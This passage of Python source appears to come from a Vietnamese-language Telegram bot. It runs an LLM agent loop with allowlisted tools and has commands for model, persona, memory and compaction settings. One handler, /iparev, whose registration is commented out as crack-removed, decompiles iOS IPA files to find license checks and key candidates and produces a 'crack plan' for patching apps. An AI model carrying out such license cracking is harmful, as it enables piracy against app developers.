                                            model=(prefs.get("model") or None))
            except Exception as exc:  # noqa: BLE001
                log.warning("vip llm fail: %s", type(exc).__name__)
                if step == 1:
                    with contextlib.suppress(Exception):
                        await bot.delete_message(chat_id, status.message_id)
                    return False        # để nhánh cũ của bot xử lý tiếp
                final_text = (f"Đã dừng sau {step - 1} bước, còn thiếu: LLM không "
                              f"phản hồi ({type(exc).__name__}).")
                break

            calls = reply.get("tool_calls") or []
            content = str(reply.get("content") or "").strip()
            if calls:
                messages.append(_vip_assistant_msg(content, calls))
                if content:
                    await st.append(chat_id, "assistant", content)
                await vip_edit_status(chat_id, status.message_id,
                                      "🔧 " + ", ".join(
                                          str(c.get("name")) for c in calls)[:80] + " …", state)
                for c in calls:
                    out = await asyncio.to_thread(
                        vip_tools.execute, str(c.get("name")),
                        [str(a) for a in (c.get("arguments") or [])])
                    messages.append({"role": "tool", "tool_call_id": c.get("id") or "call_0",
                                     "content": str(out)[:4000]})
                await st.save_task(chat_id, turn_id, step, "running", content, int(deadline))
                continue

            final_text = content
            break
    except asyncio.CancelledError:
        with contextlib.suppress(Exception):
            await bot.edit_message_text(chat_id=chat_id, message_id=status.message_id,
                                        text="🛑 Đã dừng theo yêu cầu.")
        with contextlib.suppress(Exception):
            await st.clear_task(chat_id, turn_id, mark_done=False)
        return True
    finally:
        if VIP_RUNNING.get(chat_id) is cur_task:
            VIP_RUNNING.pop(chat_id, None)

    if not final_text:
        final_text = (f"Đã dừng sau {steps_used or 0} bước, còn thiếu: câu trả lời cuối. "
                      "Thử lại với yêu cầu ngắn hơn hoặc gõ /stop.")

    reasoning = str(reply.get("reasoning_content") or "").strip()
    out_text = final_text
    if reasoning and not quiet:
        out_text = f"> 💭 {reasoning[:1200]}\n\n{final_text}"

    # lưu history
    await st.append(chat_id, "user", text)
    pinned = bool(re.search(r"0x[0-9a-fA-F]{4,}|/[\w./-]+\.(?:py|ipa|apk|plist|dylib)", final_text))
    await st.append(chat_id, "assistant", final_text, pinned=pinned)
    save_history(uid, "assistant", final_text)
    with contextlib.suppress(Exception):
        await st.clear_task(chat_id, turn_id, mark_done=True)

    with contextlib.suppress(Exception):
        await bot.delete_message(chat_id, status.message_id)

    chunks = vip_format.split_message(out_text, 3700) or [out_text]
    for chunk in chunks:
        html_chunk = vip_format.md_to_html(chunk)
        try:
            await bot.send_message(chat_id, html_chunk, parse_mode=ParseMode.HTML,
                                   disable_web_page_preview=True)
        except Exception:  # noqa: BLE001
            await send_plain(chat_id, chunk)
    return True


# ── lệnh mới ─────────────────────────────────────────────────────────────────
@dp.message(Command("think"))
async def cmd_think(message: Message, command: CommandObject) -> None:
    arg = (command.args or "").strip().lower()
    st = vip_memory.store()
    cid = str(message.chat.id)
    alias = {"low": "low", "thap": "low", "thấp": "low", "med": "medium",
             "medium": "medium", "high": "high", "cao": "high"}
    if not arg:
        prefs = await st.get_prefs(cid)
        return await send_html(
            message.chat.id,
            f"effort = <b>{html_escape(str(prefs.get('effort') or vip_default_effort()))}</b> "
            f"(mặc định env: {html_escape(str(REASONING_EFFORT))})\n"
            "Dùng: <code>/think low|med|high</code>")
    if arg not in alias:
        return await send_html(message.chat.id, "❌ Chỉ có: low / med / high")
    await st.set_prefs(cid, effort=alias[arg])
    await send_html(message.chat.id, f"✅ effort = <b>{alias[arg]}</b>")


@dp.message(Command("model"))
async def cmd_model(message: Message, command: CommandObject) -> None:
    """[VIP-INTEGRATION] /model <tên> — ép model cho mọi provider (hoặc auto)."""
    st = vip_memory.store()
    cid = str(message.chat.id)
    name = (command.args or "").strip()
    if not name:
        prefs = await st.get_prefs(cid)
        return await send_html(
            message.chat.id,
            f"model = <b>{html_escape(str(prefs.get('model') or 'auto'))}</b>\n"
            "Dùng: <code>/model &lt;tên&gt;</code> · <code>/model auto</code>")
    if name.lower() in ("auto", "default", "reset", "off"):
        await st.set_prefs(cid, model=None)
        return await send_html(message.chat.id, "✅ model = <b>auto</b> (theo provider)")
    await st.set_prefs(cid, model=name)
    await send_html(message.chat.id, f"✅ model = <b>{html_escape(name)}</b>")


@dp.message(Command("quiet"))
async def cmd_quiet(message: Message) -> None:
    st = vip_memory.store()
    cid = str(message.chat.id)
    prefs = await st.get_prefs(cid)
    new = not bool(prefs.get("quiet"))
    await st.set_prefs(cid, quiet=new)
    await send_html(message.chat.id,
                    "🔇 quiet = BẬT (ẩn reasoning 💭)" if new else "🔊 quiet = TẮT (hiện reasoning 💭)")


@dp.message(Command("remember"))
async def cmd_remember(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    if "=" not in raw:
        return await send_html(message.chat.id, "Dùng: <code>/remember key=value</code>")
    key, val = raw.split("=", 1)
    key, val = key.strip(), val.strip()
    if not key or not val:
        return await send_html(message.chat.id, "Dùng: <code>/remember key=value</code>")
    await vip_memory.store().set_fact(str(message.chat.id), key, val)
    await send_html(message.chat.id,
                    f"🧠 Đã nhớ <code>{html_escape(key)}</code> = {html_escape(val[:300])}")


@dp.message(Command("persona"))
async def cmd_persona(message: Message, command: CommandObject) -> None:
    st = vip_memory.store()
    cid = str(message.chat.id)
    raw = (command.args or "").strip()
    if not raw:
        active = await st.get_fact(cid, "_persona")
        names = await st.list_personas(cid)
        body = "Danh sách persona: " + (", ".join(names) if names else "(chưa có)")
        return await send_html(
            message.chat.id,
            "<b>🎭 PERSONA</b>\n" + html_escape(body) + "\n"
            f"đang dùng: <b>{html_escape(active or '—')}</b>\n"
            "Dùng: <code>/persona &lt;name&gt;</code> · <code>/persona &lt;name&gt; &lt;mô tả&gt;</code> · "
            "<code>/persona off</code>")
    parts = raw.split(maxsplit=1)
    name = parts[0].strip()
    if name.lower() in ("off", "none", "reset"):
        await st.set_fact(cid, "_persona", "")
        return await send_html(message.chat.id, "🎭 Đã tắt persona.")
    if len(parts) > 1 and parts[1].strip():
        await st.set_persona(cid, name, parts[1].strip())
    existing = await st.get_persona(cid, name)
    if existing is None:
        return await send_html(
            message.chat.id,
            f"❌ Chưa có persona <b>{html_escape(name)}</b>. Thêm mô tả: "
            f"<code>/persona {html_escape(name)} Bạn là ...</code>")
    await st.set_fact(cid, "_persona", name)
    await send_html(message.chat.id, f"🎭 persona = <b>{html_escape(name)}</b>")


@dp.message(Command("skill"))
async def cmd_skill(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    if not raw:
        names = vip_tools.tool_names()
        return await send_html(
            message.chat.id,
            "<b>🧰 SKILLS trong allowlist</b>\n" + html_escape(", ".join(names)) +
            "\nDùng: <code>/skill &lt;name&gt; [args...]</code>")
    parts = raw.split()
    name, args = parts[0], parts[1:]
    status = await bot.send_message(message.chat.id, f"🔧 {name} …")
    out = await asyncio.to_thread(vip_tools.execute, name, args)
    with contextlib.suppress(Exception):
        await bot.delete_message(message.chat.id, status.message_id)
    for chunk in vip_format.split_message(out, 3700):
        await send_plain(message.chat.id, chunk)


@dp.message(Command("compact"))
async def cmd_compact(message: Message) -> None:
    st = vip_memory.store()
    chat_id = message.chat.id
    cid = str(chat_id)
    hist = await st.get(chat_id, 200)
    sys_prompt = vip_system_prompt()
    model = vip_cap_model("think")
    msgs = [{"role": "system", "content": sys_prompt}] + _vip_clean_history(hist)
    before = vip_compact.tokens_estimate(msgs)
    new_msgs, done = vip_compact.compact(msgs, sys_prompt, model, force=True)
    if not done:
        return await send_html(message.chat.id, "Không có gì để nén.")
    body = [m for m in new_msgs if m.get("role") != "system"]
    await st.replace_history(chat_id, body)
    after = vip_compact.tokens_estimate(new_msgs)
    await send_html(
        message.chat.id,
        f"🗜️ Đã nén: <b>{before}</b> → <b>{after}</b> token ước tính. "
        "System prompt + facts vẫn giữ nguyên.")


@dp.message(Command("stop"))
async def cmd_stop(message: Message, state: FSMContext) -> None:
    await state.clear()
    cancelled = 0
    # [AGENT-MODE] dừng agent đang chạy
    if vip_task_registry is not None:
        with contextlib.suppress(Exception):
            if vip_task_registry.cancel(message.chat.id):
                cancelled += 1
    if vip_memory is not None:
        with contextlib.suppress(Exception):
            await vip_memory.clear_pending(message.chat.id)
    task = VIP_RUNNING.get(message.chat.id)
    if task is not None and not task.done():
        task.cancel()
        cancelled += 1
    for t in TASKS.values():
        if t.user_id == message.from_user.id and t.status == "running":
            t.cancel.set()
            cancelled += 1
    await send_html(message.chat.id, f"🛑 Đã dừng {cancelled} task.")


# [CRACK-REMOVED] @dp.message(Command("iparev"))
async def cmd_iparev(message: Message, command: CommandObject) -> None:
    """[VIP-INTEGRATION] mục 7: dịch ngược IPA để crack key."""
    raw = (command.args or "").strip().strip('"')
    path: Optional[Path] = None
    if raw:
        try:
            path = _safe_workspace_path(raw)
        except V89Error as exc:
            return await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")
    if path is None and not raw:
        path = _current_file(message.from_user.id)
    if path is None or not Path(path).exists():
        return await send_html(
            message.chat.id,
            "Dùng: <code>/iparev &lt;đường_dẫn.ipa&gt;</code> (hoặc gửi file .ipa lên rồi gõ /iparev)\n"
            "Bot sẽ dịch ngược: bundle/arch/FairPlay → endpoint → chuỗi license → "
            "class/selector nghi kiểm key → ứng viên key → kế hoạch crack.")
    status = await bot.send_message(message.chat.id, "🔬 Đang dịch ngược IPA…")
    try:
        rep = await asyncio.to_thread(vip_iparev.analyze_to_file, Path(path),
                                      vip_tools.workspace_dir())
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        f"❌ {type(exc).__name__}: {exc}")
        return
    with contextlib.suppress(Exception):
        await bot.delete_message(message.chat.id, status.message_id)
    text = vip_iparev.render_report(rep)
    for chunk in vip_format.split_message(text, 3700):
        await send_plain(message.chat.id, chunk)
    if rep.get("ok") and rep.get("crack_plan"):
        await send_plain(message.chat.id,
                         "→ Dùng /owngate (dylib gate) hoặc /keyvip /keyclass /hookvip "
                         "để vá tiếp theo kế hoạch trên.")


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        raise SystemExit(selftest(with_build="--build" in sys.argv))
    if "--migrate" in sys.argv:
        i = sys.argv.index("--migrate")
        target = Path(sys.argv[i + 1]) if len(sys.argv) > i + 1 and not sys.argv[i + 1].startswith("-") else None
        print(re.sub(r"<[^>]+>", "", migrate_legacy_memory(target)))
        raise SystemExit(0)
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        print("bye")
